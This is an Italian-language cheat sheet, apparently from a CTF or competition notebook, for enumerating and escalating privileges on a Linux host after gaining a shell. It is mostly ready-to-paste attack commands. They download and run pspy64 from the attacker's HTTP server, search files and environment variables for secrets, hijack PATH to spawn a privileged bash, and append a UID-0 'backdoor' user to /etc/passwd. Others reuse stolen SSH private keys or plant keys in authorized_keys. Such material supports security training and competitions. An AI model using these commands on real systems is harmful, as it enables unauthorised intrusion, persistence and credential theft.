---
tags:
  - linux
  - privesc
  - enumeration
  - suid
  - cron
  - ssh
---

# 🐧 Linux – Enumeration & Privilege Escalation

← Torna a [[00_INDEX_GARA]]

> [!info] Quando aprire questo file
> Hai ottenuto una shell su una macchina Linux (es. come `www-data` o utente locale) e devi **capire cosa c'è sul sistema** e **scalare a un altro utente o `root`**.

**Mappa rapida:** [[#1. Better Shell & Trasferimento Tool (es. `pspy64`)]] · [[#2. Enumeration Sistematica (Copia-Incolla)]] · [[#3. Vettori Principali di Privilege Escalation]] · [[#4. Promemoria Permessi Linux]]

---

## 1. Better Shell & Trasferimento Tool (es. `pspy64`)

```bash
# Upgrade a shell interattiva TTY
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Passare pspy64 o script sul target:
# 1) Via SCP
scp ./pspy64 utente@<IP_TARGET>:/tmp/
# 2) Se SCP è disabilitato, avvia server HTTP sul tuo PC e scarica dal target
python3 -m http.server 8000
curl http://<TUO_IP>:8000/pspy64 -o /tmp/pspy64 && chmod +x /tmp/pspy64 && /tmp/pspy64
```

---

## 2. Enumeration Sistematica (Copia-Incolla)

### Utente, Ambiente, File & Log
```bash
whoami && id && groups            # Chi sono, UID/GID e gruppi
uname -a                          # Kernel e architettura
printenv                          # Variabili d'ambiente (spesso token/segreti!)
history                           # Comandi eseguiti in precedenza
ls -lah ~                         # File nascosti nella home (.ssh, .bash_history...)
cat /etc/passwd                   # Utenti di sistema (formato: nome:x:uid:gid:commento:home:shell)
cat /etc/hosts                    # Host locali configurati
cat /var/log/auth.log             # Log autenticazioni (se leggibile)
```

### `sudo`, SUID/SGID, Capabilities & Cronjob
```bash
# Cosa posso eseguire con sudo? (Cerca sempre su GTFObins!)
sudo -l

# Tutti i file con bit SUID attivo (eseguiti con EUID del proprietario)
find / -perm -u=s -type f 2>/dev/null

# File con SUID o SGID
find / -type f \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2>/dev/null

# File di uno specifico utente o gruppo
find / -user nomeutente 2>/dev/null
find / -group nomegruppo 2>/dev/null

# Capabilities Linux assegnate ai binari
getcap -r / 2>/dev/null

# Cronjob e processi attivi
crontab -l
ls -la /var/spool/cron/crontabs /etc/cron.*
ps aux
top
# Per vedere cronjob ed esecuzioni periodiche altrui senza root: lancia ./pspy64
```

---

## 3. Vettori Principali di Privilege Escalation

### A. `sudo -l`, SUID & Capabilities → GTFObins
1. Controlla il binario trovato su **[GTFObins](https://gtfobins.github.io/)**: cerca le sezioni **`sudo`**, **`suid`**, **`capabilities`**, **`shell`**, **`file read/write`**.
2. Comandi di switch utente una volta trovata una password o ottenuto accesso:
   ```bash
   su nomeutente                   # Cambia utente (richiede password)
   su - nomeutente                 # Cambia utente caricando anche il suo ambiente
   su -p utente -c "comando"       # Preserva l'ambiente corrente
   sudo -u altro_utente comando    # Esegue come altro utente se permesso da sudo -l
   ```

### B. `$PATH` Hijacking (su binari SUID / Cron con comandi relativi)
Se un binario SUID o uno script cron esegue un comando **senza percorso assoluto** (es. `cat` invece di `/bin/cat`), Linux lo cerca nelle directory di `$PATH` da sinistra a destra:
```bash
# 1. Crea un falso comando in /tmp (es. falso 'cat')
echo '#!/bin/bash' > /tmp/cat
echo '/bin/bash -p' >> /tmp/cat    # -p mantiene i privilegi effettivi SUID!
chmod +x /tmp/cat

# 2. Anteponi /tmp al PATH e lancia il binario vulnerabile
export PATH=/tmp:$PATH
/usr/bin/binario_suid
```

### C. `/etc/passwd` Scrivibile (Aggiunta Utente UID 0)
Valido **solo** se `ls -l /etc/passwd` mostra permessi di scrittura per il tuo utente:
```bash
# 1. Genera l'hash SHA-512 della nuova password
openssl passwd -6 password123

# 2. Appendi la riga con UID=0 (root) a /etc/passwd
echo 'backdoor:<HASH_GENERATO>:0:0:root:/root:/bin/bash' >> /etc/passwd
su backdoor
```

### D. Accesso SSH tramite Chiavi (`id_rsa` / `authorized_keys`)
- **Se leggi la chiave privata altrui** (`/home/<utente>/.ssh/id_rsa`):
  ```bash
  chmod 600 id_rsa
  ssh -i id_rsa utente@<IP_TARGET>
  ```
- **Se hai scrittura su `.ssh/` di un utente** (inserisci la tua chiave pubblica `/home/kali/.ssh/id_ed25519.pub` in `/home/<utente>/.ssh/authorized_keys`):
  ```bash
  chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized_keys
  ssh -i ~/.ssh/id_ed25519 utente@<IP_TARGET>
  ```

---

## 4. Promemoria Permessi Linux
- Ordine: **Proprietario (u) · Gruppo (g) · Altri (o)** (`r`=4, `w`=2, `x`=1).
- `chmod +x file` (eseguibile) | `chmod +w file` (scrivibile) | `chmod +r file` (leggibile) | `chmod 777 file` (tutto a tutti).
- **SUID (`u+s`):** eseguito con l'effective UID del proprietario. **SGID (`g+s`):** eseguito con l'effective GID del gruppo.
